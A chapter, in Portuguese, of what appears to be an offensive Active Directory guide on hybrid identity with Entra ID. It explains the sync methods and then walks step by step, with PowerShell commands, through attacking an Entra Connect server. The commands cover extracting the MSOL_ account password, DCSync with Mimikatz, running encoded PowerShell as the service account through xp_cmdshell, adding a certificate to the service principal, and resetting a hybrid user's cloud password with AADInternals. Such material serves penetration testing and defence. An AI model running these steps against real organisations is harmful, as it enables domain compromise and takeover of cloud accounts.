# 10. Identidade híbrida: o AD e a nuvem

## O conceito

Quase toda empresa hoje tem recursos no datacenter **e** na nuvem (e-mail, armazenamento, aplicações). Manter duas contas por pessoa é ruim para todos. A solução é a **identidade híbrida**: uma única identidade para tudo, com o AD local **sincronizado** com o diretório de nuvem da Microsoft, o **Entra ID** (antigo Azure AD).

<figure><img src="../../.gitbook/assets/ad-fig-53.svg" alt="O servidor de sincronização fica entre os dois mundos e tem credenciais poderosas nos dois"><figcaption><p>O servidor de sincronização fica entre os dois mundos e tem credenciais poderosas nos dois</p></figcaption></figure>

Vocabulário de nuvem necessário:

| Termo | Significado |
|---|---|
| **Tenant** | A instância do Entra ID de uma organização |
| **Service principal** | A identidade de um **aplicativo** no tenant. Autentica-se com segredo ou certificado, sem interação humana |
| **Token de acesso** | A prova de identidade perante uma API da nuvem. Equivale, em papel, ao ticket Kerberos |
| **ImmutableId** | O identificador que liga o usuário da nuvem ao usuário local |

## As formas de integrar

| Método | Onde a senha é conferida | Observação |
|---|---|---|
| **Password Hash Sync (PHS)** | No Entra ID | O mais simples e o mais usado |
| **Pass-Through Authentication (PTA)** | No AD local, por um agente | A nuvem repassa a tentativa de logon |
| **Federation** | Em um servidor de federação (AD FS) | A nuvem redireciona o usuário |

No **PHS**, o servidor envia à nuvem os usuários e **um hash derivado do hash da senha** de cada um. A sincronização de senhas roda a cada dois minutos. Depois disso, a nuvem confere as senhas sozinha.

Dois detalhes do PHS que surpreendem:

- **Grupos de segurança embutidos não são sincronizados.**
- Por padrão, a **expiração** da senha e da conta local **não é refletida** na nuvem. Um usuário com a senha expirada localmente pode continuar entrando na nuvem com a senha antiga.

## Por que o servidor de sincronização é tão valioso

Para sincronizar senhas, o servidor precisa **ler os hashes do AD local**. Para gravar na nuvem, precisa de **uma identidade com poder sobre os usuários sincronizados**. A instalação cria as duas:

<figure><img src="../../.gitbook/assets/ad-fig-54.svg" alt="As duas identidades criadas pela sincronização. Ambas têm a credencial guardada no mesmo servidor"><figcaption><p>As duas identidades criadas pela sincronização. Ambas têm a credencial guardada no mesmo servidor</p></figcaption></figure>

{% code title="A conta de sincronização no AD local denuncia onde está o servidor" %}
```
sAMAccountName : MSOL_7ab98237daf5
description    : Account created by Microsoft Azure Active Directory Connect ... running on computer
                 SRV-ADCONNECT configured to synchronize to tenant acme.onmicrosoft.com.
                 └── o nome do servidor está na descrição, legível por qualquer usuário
```
{% endcode %}

### Na prática: achar a conta e o servidor de sincronização

A conta `MSOL_` é um usuário comum do domínio sincronizado (aqui, a raiz), e a busca é pelo prefixo do nome, com o **módulo ActiveDirectory**. Depois de chegar ao servidor como administrador, dois comandos confirmam a instalação e mostram com que conta o serviço roda.

```powershell
# de qualquer máquina, com um usuário comum
Get-ADUser -Filter "samAccountName -like 'MSOL_*'" -Server acme.local -Properties * | select SamAccountName,Description | fl
# já no servidor: os conectores de sincronização (um para o AD local, outro para o Entra ID)
Get-ADSyncConnector
# as contas de serviço gerenciadas do domínio: uma delas costuma ser a do serviço de sincronização
Get-ADServiceAccount -Filter *
```

O `Get-ADSyncConnector` vem de um módulo que a própria instalação do Entra Connect traz. Nos parâmetros de conectividade de cada conector aparecem o nome da conta `MSOL_`, o tenant e o **ID do aplicativo** do service principal. Anote esse ID: ele é necessário no caminho da nuvem.

{% hint style="success" %}
**Em uma frase**

Quem administra o servidor de sincronização tem, na prática, o direito de replicar o AD local e o de redefinir senhas de usuários na nuvem. Ele deve ser tratado como um Domain Controller.
{% endhint %}

## Os dois caminhos a partir do servidor

<figure><img src="../../.gitbook/assets/ad-fig-55.svg" alt="De administrador do servidor de sincronização para o AD local e para a nuvem"><figcaption><p>De administrador do servidor de sincronização para o AD local e para a nuvem</p></figcaption></figure>

**Para o AD local.** A senha da conta `MSOL_` fica cifrada no banco de dados do serviço, e a chave para decifrá-la está no próprio servidor. Um administrador local recupera a senha em texto claro e passa a poder replicar o diretório. Como essa conta replica o tempo todo por função, o uso dela chama pouca atenção.

### Na prática: extrair a senha da conta MSOL e replicar

Existem scripts públicos que fazem o que o parágrafo acima descreve (o mais conhecido saiu da pesquisa de Adam Chester, do blog XPN): consultam o banco local do serviço, obtêm a chave no próprio servidor e devolvem domínio, usuário e senha em texto claro. O script roda no servidor de sincronização, como administrador local. Com a senha, abre-se na sua máquina um processo com identidade de rede (logon tipo 9, capítulo [4](credenciais-e-sessoes-de-logon.md)) e replica-se com o **Mimikatz**.

```powershell
# 1. no servidor de sincronização: rodar o script de extração
.\<script de extração>.ps1
# 2. na sua máquina: um processo com a identidade de rede da conta (o runas pede a senha)
runas /user:acme.local\MSOL_<identificador> /netonly cmd
# 3. nesse processo: replicar a conta que interessa
mimikatz.exe "lsadump::dcsync /user:acme\administrator /domain:acme.local" "exit"
```

O script abre um processo PowerShell novo para fazer a consulta, então os cuidados do capítulo [12](../as-defesas/operando-sob-defesa.md) precisam valer também para ele. O passo 3 pode ser feito sem prompt elevado com o **DSInternals** (módulo PowerShell que entende os formatos internos do AD): `Get-ADReplAccount -SamAccountName administrator -Server dc01`.

**Para a nuvem.** O service principal se autentica com um certificado guardado no repositório da conta que roda o serviço de sincronização. Quem executa código como essa conta consegue autenticar-se como o service principal e, com o direito de sincronização, **redefinir a senha de um usuário híbrido**. Depois é só entrar na nuvem como esse usuário.

A conta do serviço costuma ser gerenciada (uma sMSA ou gMSA, capítulo [7](senhas-gerenciadas.md)), então não há senha para roubar. A saída é **executar código no contexto dela**, por exemplo pelo banco de dados local que o próprio serviço usa.

### Na prática: executar código como a conta do serviço

O banco de dados local executa comandos do sistema com a identidade da conta do serviço. Um administrador do servidor pede a ele que rode um script por `xp_cmdshell`. O script vai codificado em base64, para não esbarrar nas aspas da consulta nem no antivírus.

```powershell
# 1. o script que deve rodar como a conta do serviço, convertido em base64
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes((Get-Content "<script.ps1>" -Raw)))
# 2. a consulta: habilita o xp_cmdshell e chama o PowerShell com esse base64
$cmd = "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'powershell.exe -NoProfile -EncodedCommand <base64 do passo 1>'"
```

A consulta é entregue ao banco por um pequeno script de conexão. São três etapas, cada uma com o seu script, sempre por esse mesmo canal:

1. listar o repositório de certificados da conta do serviço, para confirmar que o certificado do service principal está lá;
2. com esse certificado, obter como o service principal um token do Microsoft Graph e a prova de posse da chave;
3. com os dois, registrar um **certificado novo** no service principal e exportá-lo em `.pfx`.

O token e a prova de posse valem por poucos minutos, então os passos 2 e 3 são feitos em seguida. O `.pfx` que sai do passo 3 é levado para a sua máquina.

### Na prática: do certificado do service principal à senha de um usuário

Com o `.pfx` em mãos, o resto roda na sua máquina. O **Az.Accounts**, módulo PowerShell oficial da Microsoft, autentica como o service principal e pede um token para o serviço de sincronização. O **AADInternals**, um módulo PowerShell de pesquisa sobre o Entra ID, usa esse token para gravar a senha.

```powershell
# 1. autenticar como o service principal, com o certificado
$tenantid = Get-AADIntTenantID -Domain acme.onmicrosoft.com
Connect-AzAccount -ServicePrincipal -Tenant $tenantid -ApplicationId <ID do aplicativo do service principal> -CertificatePath <certificado.pfx>
# 2. token de acesso para o serviço de sincronização do Entra, convertido em texto
$entrasynctoken = (Get-AzAccessToken -ResourceUrl <ID do serviço de sincronização do Entra>).Token
$plaintextentrasynctoken = [System.Runtime.InteropServices.Marshal]::PtrToStringBSTR([System.Runtime.InteropServices.Marshal]::SecureStringToBSTR($entrasynctoken))
# 3. o ImmutableId do alvo: o objectGUID do usuário local, em base64
[Convert]::ToBase64String((Get-ADUser -Identity "ana" -Properties objectGUID).objectGUID.ToByteArray())
# 4. gravar a senha nova no usuário da nuvem
Set-AADIntUserPassword -SourceAnchor "<ImmutableId>" -Password "<senha nova>" -AccessToken $plaintextentrasynctoken
```

O ID do passo 2 identifica o serviço de sincronização da Microsoft, e não o seu tenant. Depois do passo 4, entra-se na nuvem como o usuário, com a senha nova, até onde os limites abaixo deixarem.

## Os limites

- **MFA.** Redefinir a senha não contorna um segundo fator. Portais administrativos exigem MFA.
- **Password writeback** não vem habilitado: a senha redefinida na nuvem não volta para o AD local.
- O ganho é **o que aquele usuário pode fazer na nuvem**. Um usuário sem papéis lá vale pouco; um administrador de assinatura vale muito.

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

A sincronização com a nuvem concentra, em um servidor comum, credenciais equivalentes às de um Domain Controller e às de um administrador de identidades da nuvem.
{% endhint %}
